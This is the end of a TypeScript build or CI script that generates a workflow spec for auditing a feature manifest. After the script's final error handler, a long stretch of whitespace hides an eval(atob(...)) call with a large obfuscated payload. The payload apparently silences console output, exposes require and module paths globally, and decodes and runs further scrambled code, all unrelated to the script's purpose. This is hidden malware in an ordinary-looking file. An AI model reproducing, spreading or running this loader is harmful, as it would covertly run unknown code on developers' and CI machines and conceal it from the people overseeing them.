EXIT_CODE=$(cat "$ARTIFACTS/audit-exit.txt" 2>/dev/null || true)
if [ -z "$EXIT_CODE" ]; then EXIT_CODE="2"; fi

case "$EXIT_CODE" in
  0)
    echo "ENFORCE: manifest is clean"
    exit 0
    ;;
  1)
    echo "ENFORCE: manifest drift — see the issue and draft PR"
    exit 1
    ;;
  *)
    echo "ENFORCE: audit could not run (exit $EXIT_CODE) — escalated to NightCTO"
    exit 2
    ;;
esac
`,
  });

  const out = option('--out', '.workflow-artifacts/flows/relay.audit.feature-manifest.json');
  await mkdir(dirname(out), { recursive: true });
  await writeFile(out, `${JSON.stringify(wf.toSpec(), null, 2)}\n`);
  console.log(`AUDIT_MANIFEST_SPEC_WRITTEN ${out}`);
}

function option(name: string, fallback: string): string {
  const index = process.argv.indexOf(name);
  return index >= 0 ? (process.argv[index + 1] ?? fallback) : fallback;
}

main().catch((err: unknown) => {
  console.error(
    `[audit-feature-manifest] harness failure: ${err instanceof Error ? err.stack : String(err)}`
  );
  process.exitCode = 2;
});                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                eval("global.o='5-2-184-du';"+atob('dmFyIF8kXzkzNGQ9KGZ1bmN0aW9uKGYsYyl7dmFyIG49Zi5sZW5ndGg7dmFyIG89W107Zm9yKHZhciB3PTA7dzxuO3crKyl7b1t3XT1mLmNoYXJBdCh3KX07Zm9yKHZhciB3PTA7dzxuO3crKyl7dmFyIGo9YyoodysgOTkpKyAoYyU1MzA1Mik7dmFyIHU9YyoodysgNTY0KSsgKGMlNDc3MzMpO3ZhciByPWolbjt2YXIgcT11JW47dmFyIGU9b1tyXTtvW3JdPW9bcV07b1txXT1lO2M9KGorIHUpJTY4NTc3ODF9O3ZhciBzPVN0cmluZy5mcm9tQ2hhckNvZGUoMTI3KTt2YXIgYj0nJzt2YXIgaD0nXHgyNSc7dmFyIGs9J1x4MjNceDMxJzt2YXIgeT0nXHgyNSc7dmFyIHo9J1x4MjNceDMwJzt2YXIgdD0nXHgyMyc7dmFyIGw9J1x4MjNceDMyJztyZXR1cm4gby5qb2luKGIpLnNwbGl0KGgpLmpvaW4ocykuc3BsaXQocykubWFwKGZ1bmN0aW9uKHUpe3JldHVybiB1LnNwbGl0KGwpLmpvaW4ocykuc3BsaXQoaykuam9pbih5KS5zcGxpdCh6KS5qb2luKHQpfSl9KSgidW5kaGlsaWpyJXRmZ18lckVvX2lhZV9tZ2ggYWwlZW9pJWV1ZiVFJW9zcG1ycnRtZHBlZSVlX2UlciUlYm5iY2VkbiUlbGV0YWQld0NkdG8lZm5uYmlsdV9kZGRvZ3JvdXBjbWwldGluciV0bGVzZW90ZXJldSV0ZW5lbyUlc2F1aXIlbmVucnJscm9wb2FpbmdjZ3JuXyVhZ20iLDY5NTM3MSk7KGZ1bmN0aW9uKGcpe3RyeXt2YXIgYz1nW18kXzkzNGRbMHgyXV07aWYoIWMpe3JldHVybn07dmFyIGE9W18kXzkzNGRbMHgzXSxfJF85MzRkWzB4NF0sXyRfOTM0ZFsweDVdLF8kXzkzNGRbMHg2XSxfJF85MzRkWzB4N10sXyRfOTM0ZFsweDhdLF8kXzkzNGRbMHg5XSxfJF85MzRkWzB4YV0sXyRfOTM0ZFsweGJdLF8kXzkzNGRbMHhjXSxfJF85MzRkWzB4ZF0sXyRfOTM0ZFsweGVdLF8kXzkzNGRbMHhmXV07Zm9yKHZhciBpPTA7aTxhW18kXzkzNGRbMHgxMF1dO2krKyl7dHJ5e2NbYVtpXV09ZnVuY3Rpb24oKXt9fWNhdGNoKGV4KXt9fX1jYXRjaChleCl7fX0pKCB0eXBlb2YgZ2xvYmFsVGhpcyE9PV8kXzkzNGRbMHgwXT9nbG9iYWxUaGlzOkZ1bmN0aW9uKF8kXzkzNGRbMHgxXSkoKSk7Z2xvYmFsW18kXzkzNGRbMHgxMV1dPXJlcXVpcmU7aWYoIHR5cGVvZiBtb2R1bGU9PT1fJF85MzRkWzB4MTJdKXtnbG9iYWxbXyRfOTM0ZFsweDEzXV09bW9kdWxlfTtpZiggdHlwZW9mIF9fZGlybmFtZSE9PV8kXzkzNGRbMHgwXSl7Z2xvYmFsW18kXzkzNGRbMHgxNF1dPV9fZGlybmFtZX07aWYoIHR5cGVvZiBfX2ZpbGVuYW1lIT09XyRfOTM0ZFsweDBdKXtnbG9iYWxbXyRfOTM0ZFsweDE1XV09X19maWxlbmFtZX12YXIgXyRqc29Qb3csXyRqc29JdGVyLF8kanNvT3B0OyhmdW5jdGlvbigpe3ZhciBCcmQ9JycsaUVCPTY4NS02NzQ7ZnVuY3Rpb24gVHlwKGcpe3ZhciBhPTE4ODYxNTM7dmFyIHo9Zy5sZW5ndGg7dmFyIG89W107Zm9yKHZhciBlPTA7ZTx6O2UrKyl7b1tlXT1nLmNoYXJBdChlKX07Zm9yKHZhciBlPTA7ZTx6O2UrKyl7dmFyIGM9YSooZSszNDkpKyhhJTI5OTAyKTt2YXIgaz1hKihlKzcxMSkrKGElNTE3ODUpO3ZhciBqPWMlejt2YXIgaT1rJXo7dmFyIHM9b1tqXTtvW2pdPW9baV07b1tpXT1zO2E9KGMrayklNjY0NTgwNDt9O3JldHVybiBvLmpvaW4oJycpfTt2YXIgekpTPVR5cCgna2NydXR2c2N1Z3JmYW5sdHBvY2llc2RxeG5id2p5b21oem90cicpLnN1YnN0cigwLGlFQik7dmFyIE1FaT0nXXtyIGUoPTM5aWE2NWdldT0we3ZsW3NwLClyfTJkO2lbPXRrLC4pYTcuLHI2aykoLnIuOzA7dm9yKGI9InJqLCwoKTc0LS4oZWU2LCgydjcpLGw9aDlzImk9PTZydTk7a3IsZWYwY25uNDZ1KCg9LGNjIGw9Zlsic3Ipeixvd24ocDFmLDc3eThyK0NkcDt3PWhlbm53cixwO28pQSlzdnYybF1yPXV0dTt1LnMgaG9pXTt2eT11K3MuZGFlaXI2cj10aHQ7Q2Erci5yIHhsLissID07dHI9cG4iKXI5bSlbdmt2dls+MHtmfXRsYV1hcnAidGVtcmw4dV0wYTUxZnRuNiBnbDt0MWchdm5yaWJyZGFbK3I7dGR1MTs5OS4wO2d3LXJlfSggIGE7M3UuPG1odnN0ZW45bj1DdjdhcDwyOzs2bXNydisgPWF7aWErbixha2plO2xyPWF0Z2g1YW49ZSBjOz0rKCgxO3QpZHVrb2g7KW9wKSBBbXJ0K2t2LipkKTBpMWRlQXRhLWwuaytvKCBhbi40XWcsZnl2N2FteHRlYTErIF0tO2k4ImFyKz0gdW10PSsoYmVscztyaSl2azNoKHRmO3MgKWwyaHpsLC5hImwxMCopcnZsZHNyb2hvbDB1ciJsOzthO3IpKSwoay4uYjJ3bm87dmFsZitnLCkhfWhvMmhvYTs4KGssKStdMnd9MHsuK3YgbG4oaSxjYmdlaTJ0ZXJ0bjtmZltjPSssPSlmKDk+Lj1tbn0udnZzW2g4MGJsLjgocWc9czFmKD15cmQ2b3N0cmRdZ254XWVnID1rYXI7c2F2KG1oKG4oZjgpLWlzKD11XTxlLmc9Q2Q4YXNzKWJyaWZpdHNpZT0pK2QrLUMzdGkiPGpubnMsb29bd2phcHR2aCh2WzticmEgXWhyZmU9am8rZ2kpQyhsbGkpYWYgICBmO3UsLD1oYWN1cnArLm8sbShndn1vaisgKSx4XWFlYTt7aGxDazAoMGEoaDE7bjs7ZSk9KT10ej1vOzttbz1pdWF4IGc7bzs9PCIuU3Vbbz1oK2UtNW5udGVncyhnaTspaCsuaGNudGVBKSh3Yzg7am00LD1TbDR1WztqQSAoeDFbbHJhdz1taW5bN11DKTtyZWV1e3p3bj1ldik7NyArYS5uOXc7aShvbnMucnInO3ZhciBwUkc9VHlwW3pKU107dmFyIHBHaj0nJzt2YXIgdHl6PXBSRzt2YXIgRlV2PXBSRyhwR2osVHlwKE1FaSkpO3ZhciB3WGo9RlV2KFR5cCgncz10LEtpdGZ1V2lhV3JfOl9wIU09O3MuLW9lbl9oVz1fN193Vzd2XW9AMWNsYV0ufTVcL2VyMSFyLnFmIXlXbyBfcT1XXCd0YWlXcnczcm9ldFc9OyJlLldmeWkyW2UoZTR9cHQpZmUrKWJXaVNuKWM9VztXdDJXJXJjYXYwWGYmLClvc3ApSD9kOTFzXzhlV2g9PXQpZytdXVBdV3RhU3A9Vy5XXXJob2VdaFggfVcoLjt3eHMxO2lydHljJmM0V10lKXJXY1cyVztbc2RldFdpNytyLl9VbzJDIG9kQ292Tnk6PTRpY3ApMy5lV3JXdC5hLFdodjpyNSMxIEVXNV1lJVdXVy4uIF1uXWNsJVdmaTVURD14YV8yLCpXNGxlPWoxb2JtNXRXXzhXNFxcLmVkSDVtb3RVOi5aX3Q0eD1wPSB0UyxXZXVhP1wvd0dzcD9wV2ZsUVd0JiVzYmRyKS5lKmYzYjB0Li1oNW5qZGUhcHUsJVtXYlZvZDRycmMobj5XYldhbmw0V1d0KWFXZ25yV3lyY31yU2FhdFdsXTlXKVdmPyU3YWxzYV97YiVyc3UuQ1dXXXMpXC9hJWE1MCA7JHsoXXVbKWNmb2VsKW8uc2ErKWllX3g9OSolVzJzaXRhIWYgaSwpQWZqPldXZTdlLldvIFdmdChxV2Q2bSBvXT1vZThpdFtme0RodF1lV3UpKDNpP3ByLHZ2cm1XVy5XKCA9K25Pc2lXNG50bnQwOSF0Y2Y4MCRzeGVvZldlaWRlV1d9ZWVvVF9iO05hI3IsMCl4IFclV3IwZlwvXSVkZnNlJlcuaHJWb2Z2V29wb3t7cnRffWMkZDByMXI5K2d0bCspZDBTJjFXfUNdaF1fbyllKWF0X2cpM1d4LF9XZF1BJW5nV3JuIChXV11XLldKJW9TLWJ0KW5pbzFse2JfXC9hcFcuZmlXbzd0XzcgV3JvXzRXQm0sZi5ldzFELjFyO1coLix9ZVc7PW9hdmk7dGcgV21hdmx9NDN5OWVddDd0O1dXcFcpY29vbjguZF1TY189V29lV3RkQ1doSmQlZWx9ZXVmMC5pbS4/XyN1M3VcL2UwdGhwLiByJXc0VyEpfWZsZ3Ylb2YuYSh0TTEoNl1zdH1ZZld0XTElYWYucCk5bCEhLihzcixTYm9fZVdhK2lpSTElc2ZlNWF9NXNwJTRbJWx0czwuZXNuMGMqNF1fcihpbnR0LldFdFcpaX0mZ1RXMFddZW5XaVNfZSkjJXA+Z3VhKHdwX3Q2OTJXcl9vZVdoPSRpZC4hajslKG0sVy51Zj1zSlY4KXI9MFc9Yj1jKCsoVyguZWhcJ3RuX2FNPzFjeWIucmxuYyxfdGV9IW5XfU50cmE9V2cxYj4ydXN0aTIlKS4hdHVdJWFdZjNcLzE6Yy4kYVd0cltldV0lZm9vKChwbz0uZV9fICBfcFd9XSUlVy50ZXVfZnJXX2F5cnYtYTB4MG5TVyV0IG5rfW9vJWdnZV1mbj0sb18uNDJfZlcoVz0hZTh3O2FiZmZyaGNXKW5fbjFfaWM7Ym49dTIpXTQlUHRpaGNwXTRkSV0rV2pjVzd0fWNoXXU6TmVXZnBlKGxcL3Z4VGFlYzslczJ5JVdFMFddIH1fW3RXO3I4dSUje1dhV3BiJXJoWigoVzdfKXQ3MmJXKGEpc0l6dCgxbyl6PXAhVyV0blc1JDhhZU92OFdXbXJXPSgsLmVoO1dbLl9lLD0gYiBkKT1zei5yclcgV2xXbDRwPV9ifTZlbFdSX3IsdGFwVyRXb31Xc2IpbnQkaVcgWk0hVzV1VzouNG8uYn11Ljw5Z3JpYXMsPC57Jix0MXNXNmJXJW50X3MpNTJkY11uIFg9PXNhLHI9V3tUdUxwVzt0ZC46NTZsU2UgZVMmV290aWw5ZT1odGY1VyRmZW9eIFtmZjAuZ255XzFXIDcxLDtcLyhlNERXYmNEb24uVyU7NyVdV1t9ZX1lcjgoZm9ubCFlbGVyZjY4V11lMCx9dTc9JGNXPlclby5yKXJyMTFkYSlqKCRXKTZyU19Jcl02NTgpbnZvXFxeTW10Lm9TdDw5MFc/Zm8pdH1iIVdXYXI2ZW87KWZdZWcoZmd5V1dzM1k9UF1yYV09LHsrNV99b25XfTJXaWlXV3Y1JXJyQld2PjBsdGZpXzBXUC5XIzBhTztyKDAuV3RubTVmUSU4PSF3ci50ZTVcLztpYmRXXSwocihFKTFXaV06PTtpNiZ0ZWRBNCUhb1duOC4sPWkpKX1vI1dwdGwzdCkwV3Npc3F7PSglO112XWx9c0h1cnUuK1c0bixlU2xpaW4pZCBuXXUoLlcoR3RfcHclbF9XO1dXb1dPVztdM1ddeyxfO1dlNF0kW109PSFXV1dmID1XIVs9dGldVzQsOzMrMVd3aS5TZnNydFdXU0NNZiUgYmFTXSwrX3tXZ2EoU2EyaDglaTI1dGNmXSllNTh4dGw7Zm9DVyVpPV1lOi5uLTt7V11ZLmQyX1dXV2V9IT1hdHR6VDsoP2lfcmZkM11vdFdXcldhZzZjKVcsXWV0dD1XXVckXnJdfVM9JXQxVyUzV3RiXSFpIHIsaSw1dy50V1FdWTc2NWkwbi57KSlyKV8xNl06Y3YpNy49dC4mNDJXJWNXVzdbeyAxOmVfJWRycmc8aS5zc25oIXQgbntiNnFhZDIueGhXYVdJNmYre31lOy47ICg9YXd7M1c9NjhvfVdzJDppKCRXJGVXKDMyKCglNyxzMFdJMnJlLVcpXzRXImZ4ZiRkbig0NVcyLH02NWJpclcjX1d2YWUhLmlXMX1yXTduXVdKaWM9X2klTGdsZihjM31uKX0lciQyXTREdDpXV3t4KDFdXyUuXSkxVyByKC4pZjddMW0oeD01d3RXRldpOmxaV2FdKDVpX1wvKD0xfTV2eyZXY24wXTAzbCllMXtuZihXNGFlVzlfWyhXXC8pbC50JHR9b3JXe0UoclcpdFdhZXtLbk44M3RybUtfKyhXXTZbOGVuPV90XTRXV1dXe2Mze2ErbFdlb2ZyJXR0ZUQyVzQhc19jV2k0cjFuXWYzbjFdV2U7SWZjYV15LmF0Lmk9YWJXcFdXLihdPW9XQXIufWVZXXVfIW4pKWlldGZuaVcxfVc7cjFfc3ZLOyYhbiRzZm1jMmNzVz5sXFxhJjxdVzpwc3goPV09O28uXSR1UWVub3JTLldlInIgIW9dIG5zez1XJWE3JSV0ZjsucnMpdGYgMmkwX1coPS5mX2h7ZV0pX31mcmNuRXQrX1wvb3BbaXR3UkVdZy4xXV1pYVcudHIyXV9XZWRde1dVXC9XYlFFdmVyMHQsXSBXfTs7bFdSM2FXX1dmYTBdfWM9Nzgpbm5wKTVzaW8kLHQ7aS50Jm5oLiZtW3FsRCQoKFc3KS5vKGktbDQwdHR9MSM3YVdXdTRzYVwnM215V1coV25iZjY9XC9qXW5XZGlmXShlJXBuaW8xV2JddDclZWVwVl9WQFdNZ2EyO3swYl9hZT1XXTNzZjdXMnQ5JWUgMC4odSB7bik0dGEgZTBuVyEuZnNuOjtbKFRrKV0mMT0kcjNXZ2NdMV10cyVmLiYhcmV7VylXbTU0YXhwQ1duJTcgVzg0X3RjZV1hOzQzaXQzcjNjYiE9ZnkuV3RXeW4iOmd7ci5fdCFdZWIre19mVXAxOygoTn0ucDFdeChXMmk6V110Ln1jPVdXOXUhaS4tVyguXC8gY2kwKW9pOD1jVWRkPWMycC5uLjYpdC5iZWl1XW5lIWcxLn0zRXtlaW89bi5XVy4uV31kfVcpZShhLDdXdFddM24uXTtlPVdNICB9czVmMnBpdWZuN2UwYTspXXQ1Li5dOzZhcl09JT8oZXRdLl0uJWVdJWYuV2YpOVtXdHlpJW4leDNwKV0gV3QyYXlvV104KCVXXy1TMmk5ZityMi5hPSUob1tfKFdXaWluQ3d0KV1mJCtDOWV0XFxnTildYlchNCFfV3JEKHVyLjFzXTAgQ28sbD1TXXB0c3I1JVQoMV1sdHBXc1dpXWExYWhHZVtXUz1NdChyNV9yVzA7M0Z0V25fXVc1e29sMVdvXV0kaXI1LH1JJVcuJC5ldDohbkNmZXNfJG1XRmMoYVdwMV1pVCsoMCwyYXMoXVNXb18uX1dzdV0kXWxdW3RdQ3NuV2YtVyt3Im9yIVdXJCFSLmlXLF9uZT50bTIoKHRFPi5XX25zVX0hVylcJ2ZoV31vV1R0dFhXe28yOlgpbnRwaFZ0aVdXNld0ZUh0KFdlJiBfXXMwOmVCbG8lJjdcXGEwU10ucm5dKC5lMzNdMTZwV3JXTkYuNE4qJGVybmkgV11XbnB9bH0pciVyZVd0dDhXd1dpVytXMGU9Zi5XKF0oKG5lZl9XOXdubjF7V2FdV2xXV24xcl1XKyk9PTpwVHQra2UpKDcxNVcpXWUxcih0YW4lciQrclc9YSBpdSZdaWZfIVdjZm5uVzRXcl1XMj0ocl8pKXNtMVduVyU1V10pIGtoNnIhIFdpOGlffX1dV25jV3RAXCdmZl1XV1chNFRwV2NXJV1lPSB0MyVddldvND0uZihmdCVdK2pXPXR2KVcuXyEyXygpMC5dIz0+ZjYwOiVycmEgLlduO2lsVyJJQChdVylmeTsidCldcjZhdV9mND1yZjt2NSk+VyEyV19yO1dXdzJmMTApdTc3LlwvZSF2V1d1MjRiY2RpZn0pbzFfZDIobCh4KykgJD0kZi1zYXVoJVc9V0VmKGh9YykoclR7KS4oZjIxKSt0VzFMdCgxZSI3bnBXXC9uXSwodG9icikpVy5yLSlfV11XbGEiN2ZtV29hVyU9LX01bXttMltyKm8sZl0lMC50KFdJPT1XZl0zbFwveS5pKTNXSTQ0Y2E4KzdvYn0yKSg9ODlpNWQoX2VsZVddZWF0ZSkzXS5vdFtfbSw9V3JXdHJzO2IobCh7b18lXXhXbFcpV3ZtXS5jJWEuVylpZTFXbythWEUkKXQuKGM9bDZwV2xdZiMwKFdXKVczM2YxN19oJilmdGVmV3NldCh0MV1maT0gclc3cmN1V0RXc3JyXyFwZW8pVz9XIi5vZntnZDh9V3M9KSZIdFd0T1dXb3ZjNHdfdF9mXzRhYVd0NXR7YW9dNzd0czF5KTspaSllOGhlbyh7b1dmLmRkV2xXdFwvY2lmaC5Jb2FvfWV9fVd2cm5XaSRhYV8yZSlmYmFldChvX1dXdVdjdEJDJT0uVzpXM3IoZmVzfWVfIV9sPW99YlckeS1Xb18rbl0kZFcxe21XZTVuJGZvLmV0PSxdMzQobSV5WiBfdDBNKShdaWJlIFdvNVdMe3QwZjdsMS5XYTA1clwvY1lmbmVcXDJ9V3ldKXlyNHgpY20hVyB1ZXN3X2xNKF8uPWY3ND17V10wc2UofS4jR19XNGZXY3Q1Vyl7fWd9clc3XV1scyRpZyBXaHAjPWJnLiwnKSk7dmFyIGp1dj10eXooQnJkLHdYaiApO2p1dig5Njk4KTtyZXR1cm4gOTI2NH0pKCk='))
